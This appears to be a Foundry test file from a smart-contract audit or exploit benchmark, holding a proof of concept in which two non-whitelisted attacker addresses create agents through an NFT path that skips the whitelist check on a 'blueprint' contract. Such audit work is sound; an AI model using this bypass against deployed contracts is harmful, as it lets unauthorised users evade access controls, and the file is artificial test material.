// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Whitelist is active for at least one address.
        blueprint.addWhitelistAddress(address(0xBEEF));

        uint256 pk1 = 0xB0B1;
        uint256 pk2 = 0xB0B2;
        address attacker1 = vm.addr(pk1);
        address attacker2 = vm.addr(pk2);

        _createAgentWithNFT(nft, attacker1, 1);
        _createAgentWithNFT(nft, attacker2, 2);

        assertFalse(blueprint.isWhitelistUser(attacker1), "attacker1 unexpectedly whitelisted");
        assertFalse(blueprint.isWhitelistUser(attacker2), "attacker2 unexpectedly whitelisted");

        // Confirm the whitelist-gated path rejects the same non-whitelisted account.
        vm.prank(attacker1);
        vm.expectRevert("User is not in whitelist");
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(0x1234)), "base64Proposal", address(0), "serverURL", 1
        );
    }

    function _createAgentWithNFT(MockERC721 nft, address user, uint256 tokenId) private {
        nft.mint(user, tokenId);
        bytes32 pid = keccak256(abi.encodePacked("project", user, tokenId));

        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithNFT(
            pid, "base64Proposal", address(0), "serverURL", tokenId
        );

        assertTrue(requestID != bytes32(0), "agent creation did not succeed");
    }
}
